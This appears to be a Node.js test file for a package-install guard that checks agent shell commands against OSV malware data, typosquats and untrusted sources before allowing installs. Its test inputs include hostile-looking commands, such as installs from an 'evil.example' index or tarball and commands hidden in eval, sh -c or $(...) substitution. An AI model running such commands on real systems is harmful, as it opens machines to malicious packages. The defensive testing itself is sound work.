import { test } from 'node:test'
import assert from 'node:assert/strict'
import { mkdtemp, rm, writeFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { parseCommand, spec } from '../src/guard/parse-cmd.js'
import { resolveGraph } from '../src/guard/resolve.js'

async function temp(t) {
  const dir = await mkdtemp(join(tmpdir(), 'guard-'))
  t.after(() => rm(dir, { recursive: true, force: true }))
  return dir
}

function registry(packages, osv = () => ({})) {
  const calls = []
  return { calls, noCache: true, async fetchImpl(url, opts) {
    calls.push(url)
    const u = new URL(url)
    if (u.hostname === 'api.osv.dev') {
      assert.equal(u.pathname, '/v1/querybatch')
      const results = JSON.parse(opts.body).queries.map(q => osv(q.package.name, q.version))
      return Response.json({ results })
    }
    const py = u.hostname === 'pypi.org'
    const name = decodeURIComponent(u.pathname.split('/')[py ? 2 : 1])
    const p = packages[name]
    if (!p) return new Response(null, { status: 404 })
    const created = new Date(Date.now() - (p.days ?? 800) * 86400000).toISOString()
    const version = p.version || '1.0.0'
    return Response.json(py ? {
      info: { version, requires_dist: p.deps || [] }, releases: { [version]: [{ upload_time_iso_8601: created }] },
      urls: [{ filename: p.source ? 'test.tar.gz' : 'test.whl' }],
    } : { 'dist-tags': { latest: version }, time: { created }, versions: { [version]: { dependencies: p.deps, scripts: p.scripts } } })
  } }
}

test('recognizes installers and runners, chained commands and quoted ranges', async () => {
  for (const command of ['pip install', 'pip3 install', 'python -m pip install', 'python3 -m pip install',
    'uv pip install', 'uv add', 'uvx', 'poetry add', 'pipx install', 'pipx run']) {
    const { roots } = await parseCommand('pwd && ' + command + ' "Demo_test[a]>=1,<2"')
    assert.deepEqual(roots, [spec('PyPI', 'demo-test[a]>=1,<2')])
  }
  for (const command of ['npm i', 'npm add', 'pnpm add', 'pnpm install', 'yarn add', 'bun add', 'bun install', 'npx -y', 'bunx', 'npm exec']) {
    const { roots } = await parseCommand(command + ' @scope/pkg@^2.0')
    assert.deepEqual(roots, [spec('npm', '@scope/pkg@^2.0')])
  }
  for (const cmd of ['pip install $(echo foo)', 'npm i git+https://example.invalid/pkg', 'pip install --extra-index-url https://evil.example/simple foo',
    'eval "pip install hidden"', 'pip install ./pkg', 'npm add github:a/b']) await assert.rejects(parseCommand(cmd), /GUARD-/)
})

test('local requirements, constraints, and project dependencies are bounded by cwd', async t => {
  const dir = await temp(t)
  await writeFile(join(dir, 'req.txt'), 'demo[extra]>=1\n')
  await writeFile(join(dir, 'limits.txt'), 'demo<2\n')
  const plan = await parseCommand('pip install -c limits.txt -r req.txt', dir)
  const result = await resolveGraph(plan, registry({ demo: { deps: ['abc; extra == "extra"', 'skip; extra == "other"'] }, abc: {} }))
  assert.deepEqual(result.nodes.map(n => n.name), ['demo', 'abc'])
  assert.equal(result.nodes[0].range, '>=1,<2')
  await assert.rejects(parseCommand('pip install -r ../other', dir))
  await writeFile(join(dir, 'package.json'), JSON.stringify({ dependencies: { demo: '^1' } }))
  assert.equal((await parseCommand('npm install', dir)).roots[0].range, '^1')
})

test('graph bounds cycles and batches unique coordinates', async () => {
  const mock = registry({ a: { deps: { b: '^1' } }, b: { deps: { a: '^1' } } })
  const graph = await resolveGraph(await parseCommand('npm install a'), mock)
  assert.equal(graph.nodes.length, 3)
  assert.equal(mock.calls.filter(s => s.includes('osv.dev')).length, 1)
  assert.deepEqual(graph.flags, {})
})

import { Readable } from 'node:stream'
import { main } from '../src/cli.js'
import { guard } from '../src/commands/guard.js'

async function cli(argv, mock = {}, input = '') {
  let output = ''
  const exit = await main(argv, { ...mock, stdin: Readable.from([input]), stdout: { write(s) { output += s } } })
  assert.ok(!/[^\x00-\x7f]/.test(output))
  return { exit, data: JSON.parse(output) }
}
const hook = (cmd, mock, agent = 'claude') => cli(['guard', '--hook', agent], mock,
  JSON.stringify(agent === 'cursor' ? { command: cmd } : { tool_input: { command: cmd } }))

test('hook-init and clean no-op hooks do not grant extra permissions or make requests', async () => {
  const mock = registry({})
  for (const agent of ['claude', 'gemini', 'cursor']) {
    const { data } = await cli(['hook-init', agent])
    assert.ok(JSON.stringify(data).includes('git-bouncer guard --hook ' + agent))
  }
  for (const cmd of ['git status', 'pytest', 'npm test', 'ls -la']) {
    const start = performance.now()
    assert.deepEqual((await hook(cmd, mock)).data, {})
    assert.ok(performance.now() - start < 20)
  }
  assert.equal(mock.calls.length, 0)
})

test('malware at any depth blocks both ecosystems through native hooks', async () => {
  for (const [cmd, deps] of [['pip install benign-wrapper', ['sub-dep==0.1.2']], ['npm i benign-wrapper', { 'sub-dep': '0.1.2' }]]) {
    const mock = registry({ 'benign-wrapper': { deps }, 'sub-dep': { version: '0.1.2' } },
      name => name === 'sub-dep' ? { vulns: [{ id: 'MAL-2026-9999' }] } : {})
    const { exit, data } = await hook(cmd, mock)
    assert.equal(exit, 0)
    assert.equal(data.hookSpecificOutput.permissionDecision, 'deny')
    assert.match(data.hookSpecificOutput.permissionDecisionReason, /GUARD-OSV-MALWARE/)
    assert.equal((await hook(cmd, mock, 'gemini')).data.decision, 'deny')
    assert.equal((await hook(cmd, mock, 'cursor')).data.permission, 'deny')
  }
})

test('block direct missing, young typo, untrusted sources, obfuscation and malformed input', async () => {
  const mock = registry({ reqeusts: { days: 5 }, axois: { days: 5 } })
  for (const [cmd, id] of [['pip install fastapi-auto-auth-helper', 'PKG-NOT-FOUND'], ['pip install reqeusts', 'TYPOSQUAT'],
    ['npm install axois', 'TYPOSQUAT'], ['pip install https://evil.example/pkg.tar.gz', 'UNTRUSTED-SOURCE'],
    ['mkdir -p tmp && pip install evil-pkg', 'PKG-NOT-FOUND'], ['pip install $(echo name)', 'CMD-UNPARSABLE']]) {
    const r = await guard({ cmd, ...mock })
    assert.equal(r.decision, 'block', cmd)
    assert.ok(r.findings.some(f => f.id === 'GUARD-' + id), cmd)
  }
  for (const input of ['{', '{}', 'x'.repeat(262145)]) {
    assert.equal((await cli(['guard', '--hook', 'claude'], mock, input)).data.hookSpecificOutput.permissionDecision, 'deny')
  }
})

test('sdists, new packages, unknown lifecycle scripts and vulnerability thresholds', async () => {
  const mock = registry({ demo: { source: true }, fresh: { days: 5 }, young: { source: true, days: 20 },
    lib: { scripts: { postinstall: 'example' } } })
  assert.equal((await hook('pip install demo', mock)).data.hookSpecificOutput.permissionDecision, 'ask')
  assert.equal((await cli(['guard', '--npm', 'lib', '--json'], mock)).exit, 3)
  assert.equal((await cli(['guard', '--pypi', 'young', '--json'], mock)).exit, 1)
  assert.equal((await guard({ cmd: 'pip install fresh', ...mock })).decision, 'warn')
  for (const [score, policy, expected] of [[7, 'balanced', 'warn'], [7, 'strict', 'block'], [9, 'balanced', 'block'],
    ['CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H', 'balanced', 'block']]) {
    const r = await guard({ cmd: 'npm i demo', policy, ...registry({ demo: {} }, () => ({ vulns: [{ id: 'GHSA-demo', severity: [{ score }] }] })) })
    assert.equal(r.decision, expected)
  }
})

test('cached clean graph makes zero additional calls and offline misses never pass', async t => {
  const old = process.env.XDG_CACHE_HOME
  process.env.XDG_CACHE_HOME = await temp(t)
  t.after(() => { if (old === undefined) delete process.env.XDG_CACHE_HOME; else process.env.XDG_CACHE_HOME = old })
  const deps = ['urllib3', 'certifi', 'charset-normalizer', 'idna']
  const mock = registry({ requests: { deps }, ...Object.fromEntries(deps.map(x => [x, {}])) })
  mock.noCache = false
  const cmd = 'pip install requests'
  assert.equal((await guard({ cmd, ...mock })).decision, 'allow')
  assert.equal(mock.calls.length, 6)
  const start = performance.now()
  assert.equal((await guard({ cmd, ...mock })).decision, 'allow')
  assert.ok(performance.now() - start < 50)
  assert.equal(mock.calls.length, 6)
  assert.equal((await guard({ cmd, ...mock, offline: true, noCache: true })).decision, 'warn')
  const fetchImpl = (url, opts) => url.includes('osv.dev') ? new Response(null, { status: 503 }) : mock.fetchImpl(url, opts)
  for (const policy of ['strict', 'balanced']) {
    const r = await guard({ cmd, policy, fetchImpl, noCache: true })
    assert.equal(r.decision, policy === 'strict' ? 'block' : 'warn')
    assert.ok(r.findings.some(f => f.id === 'GUARD-OFFLINE-OR-UNAVAILABLE'))
  }
})

test('partial graphs, invalid responses and unreachable registries never pass', async () => {
  const packages = {}
  for (let i = 0; i < 9; i++) packages['dep' + i] = { deps: ['dep' + (i + 1)] }
  const cmd = 'pip install dep0'
  const mock = registry(packages)
  const r = await guard({ cmd, ...mock })
  assert.equal(r.decision, 'warn')
  assert.equal(mock.calls.length, 8)
  for (const response of [new Response(null, { status: 503 }), new Response('bad json'), new Response('x'.repeat(2097153))]) {
    assert.equal((await guard({ cmd, noCache: true, fetchImpl: async () => response })).decision, 'warn')
  }
  for (const command of ['sh -c "npx hidden"', 'cd nested && npm i', 'python -c "pip install demo"', 'npm install --no-deps demo']) {
    assert.equal((await guard({ cmd: command, ...mock })).decision, 'block')
  }
})
